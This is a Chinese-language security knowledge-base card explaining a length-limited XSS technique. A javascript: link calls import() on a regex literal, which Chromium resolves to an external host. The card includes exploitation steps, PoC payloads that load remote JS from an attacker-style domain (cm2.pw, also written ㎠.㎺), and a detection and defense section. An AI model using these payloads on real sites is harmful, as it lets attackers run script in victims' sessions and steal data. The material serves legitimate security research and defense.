---
id: web-generic-xss-length-limit-regex-url-import-chromium
title: 长度受限 XSS 的正则字面量 URL 压缩：import(/\host/) 经 RegExp toString + 反斜杠归一化，Chromium 动态 import 加载外部 JS
type: scenario
domain: web
path: web/generic/xss
technique: length-limit-regex-literal-url-dynamic-import
tags:
- xss
- length-limit
- javascript-uri
- dynamic-import
- regex
- url-parsing
- chromium
- payload-construction
- idn
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T19:09:39+08:00'
  notes: '已对照原文与截图核对：href javascript: URI 32 字符限制下，payload javascript:import(/\cm2.pw/) 实测 28 字符、兼容字符域 javascript:import(/\㎠.㎺/) 实测 25 字符（原文标注 24），RegExp toString 得 /\cm2.pw/ 经 URL 解析器反斜杠归一化为 //cm2.pw/，Chromium 动态 import 加载外部模块 JS，与原文 POC 及 img/02 一致；卡内按实测字符数并注明原文标注。dedup 复跑除自身（trigram 1.0）外，与同文 jquery-getscript 卡判 duplicate（cos 0.9627），两卡 sink（Chromium import 对 jQuery getScript）、前置条件与 PoC 不同，按知识库按 sink 分卡惯例保留并列（既有 href javascript: eval(name) 与 iframe name eval(name) 两张 verified 卡亦为类似并列），dup-scan.json 无涉及 pair。审阅时修正了字符数笔误（/\cm2.pw/ 为 9 字符，''//cm2.pw'' 为 10 字符）并同步草稿。未实机验证浏览器行为。'
url: /docs/web/generic/xss/web-generic-xss-length-limit-regex-url-import-chromium/
draft: false
kb_aliases:
- import(/\host/)
- 正则字面量作 URL
- RegExp toString 协议相对地址
- 动态 import 外部 JS
- Chromium import XSS
- 反斜杠 URL 归一化
- 25 字符 XSS
---

## 一句话结论

在 `<a href="javascript:...">` 这类仅约 32 字符预算的注入点里，可把 URL 写成 JS 正则字面量 `/\host/`：`RegExp.prototype.toString()` 产出 `"/\host/"`，URL 解析器在特殊 scheme 下把 `\` 当 `/` 归一化，于是它变成协议相对地址 `//host/`；Chromium 系浏览器的动态 `import()` 会把它当地址加载并执行外部模块 JS——即 `javascript:import(/\cm2.pw/)`（28 字符，兼容字符域 `javascript:import(/\㎠.㎺/)` 仅 25 字符）即可把真正载荷外置到攻击者服务器。

## 原理

- **sink 上下文**：注入点在 `<a href="javascript:...">` 的 `javascript:` 伪协议内，点击后在页面自身源执行后续 JS。
- **`import()` 参数会被 ToString**：动态 `import(specifier)` 对参数做字符串转换（`ToString`）。传入正则字面量时调用 `RegExp.prototype.toString()`，返回 `"/" + source + "/"`，对 `/\cm2.pw/` 得到字符串 `"/\cm2.pw/"`（首字符 `/`，第二个字符是反斜杠）。
- **URL 解析器的反斜杠归一化**：按 WHATWG URL 规则，特殊 scheme（http/https 等）解析相对 URL 时把 `\` 视同 `/`。以 `https://victim.example/` 为基址解析 `"/\cm2.pw/"`，前两字符 `/\` 变成 `//`，得到协议相对地址 `//cm2.pw/` → `https://cm2.pw/`。正则字面量因此充当了一种很短的“协议相对 URL”写法：`/\cm2.pw/` 共 9 字符，比需要带引号的 `'//cm2.pw'`（10 字符）还省，且不用引号。
- **域名字符再压缩（IDN 兼容字符）**：`cm2.pw` 可写成 `㎠.㎺`——㎠（U+33A0，SQUARE CM SQUARED，NFKC 分解 `cm2`）、㎺（U+33BA，SQUARE PW，分解 `pW` 后小写为 `pw`），单个 Unicode 字符经 IDNA/UTS46 映射为多个 ASCII 字母。域名 6 字符压到 3 字符，`javascript:import(/\㎠.㎺/)` 实测 25 字符（原文标注 24）。
- **为什么只在 Chromium 生效**：原文实测仅在基于 Chromium 的浏览器成功（Firefox 等对 `javascript:` 内动态 import/正则地址的处理不同）。
- **跨源约束**：动态 import 按模块脚本以 CORS 模式抓取，攻击者域名需返回 `Access-Control-Allow-Origin: *`（或匹配源）与 JS MIME；模块内容即被执行的 JS（如 `alert(1)`，Promise 未处理不影响执行）。
- **限制**：CSP `script-src` 会约束动态 import（内联 javascript: 本身还受是否允许 inline 约束）；`import` 被过滤（如关键字黑名单）或非 Chromium 浏览器时失效。

## 触发条件

- 注入点在 HTML 属性内的 `javascript:` 链接（需点击触发），长度上限约 32 字符以内。
- 受害者浏览器为 Chromium 系（Chrome/Edge 等）。
- 攻击者可控制一个提供模块 JS 的域名，且该域名返回 CORS 允许头与 JS 内容类型。
- 页面 CSP 不拦截该外域脚本/动态 import；`javascript:` 未被过滤。

## 利用步骤

1. 确认 `href="javascript:..."` 可执行、`import` 未被过滤，量出字符预算（如 32）。
2. 在攻击者域名部署任意 JS（如读取 Cookie/发起请求），响应头加 `Access-Control-Allow-Origin: *`、`Content-Type: text/javascript`。
3. 准备短域名或兼容字符域名（如 `㎠.㎺` → `cm2.pw`）以压缩长度。
4. 注入 `<a href="javascript:import(/\㎠.㎺/)">Click</a>`（明文域名版本 `javascript:import(/\cm2.pw/)`），诱导 Chromium 用户点击。
5. 动态 import 加载外部模块并执行，完成后续利用。

## PoC

```html
<a href="javascript:import(/\㎠.㎺/)">Click</a>
```

```text
# 等价明文域名写法（较长，28 字符）
javascript:import(/\cm2.pw/)

# 字符数
javascript:import(/\㎠.㎺/)   -> 25
javascript:import(/\cm2.pw/)  -> 28
```

```text
原文演示的完整反射 URL（点击 Click 后弹窗）：
https://victim.example/?xss=<a href="javascript:import(/\cm2.pw/)">Click</a>
```

## 变体与关联

- 同一“正则字面量充当协议相对 URL”压缩法配合 jQuery 的两个 sink：`$.getScript(/\host/)` 见 [[web-generic-xss-length-limit-regex-url-jquery-getscript]]，`$.get(/\host/)`（jQuery <= 3.0）见 [[web-generic-xss-length-limit-regex-url-jquery-get-content-type]]。
- 兼容字符缩短域名的更多细节与其他最短 payload 构造见 [[web-generic-xss-shortest-payload-script-src-idn-domain]]、[[web-generic-xss-short-payload-idn-domain-https-redirect-hosting]]。
- `eval(name)` + window.name 的另一条最短路径见 [[web-generic-xss-length-limit-href-js-uri-eval-name]]。
- 同源可控 JS 端点（JSONP 等）作为 `import()` 目标时无需跨域 CORS，可参考同源脚本 gadget 相关卡。

## 检测与防御

- **协议白名单**：href 等 URL 属性仅允许 http/https/相对路径，拒绝 `javascript:`；同步拦截超短输入中的 `import(`、`eval(` 等特征。
- **CSP**：设置 `script-src` 白名单（不含攻击者域）并避免 `unsafe-inline`/`unsafe-eval` 放宽；严格 CSP 下 javascript: URI 与动态 import 都会受限。
- **不把长度限制当安全边界**：长度过滤无法约束运行时通道（正则 toString、URL 归一化、IDN 映射都在浏览器侧完成）。
- **检测**：请求参数/日志中出现 `javascript:` 后紧跟 `import(`、`/\` 这类正则反斜杠序列；短参数被反射进 href 时产生告警。

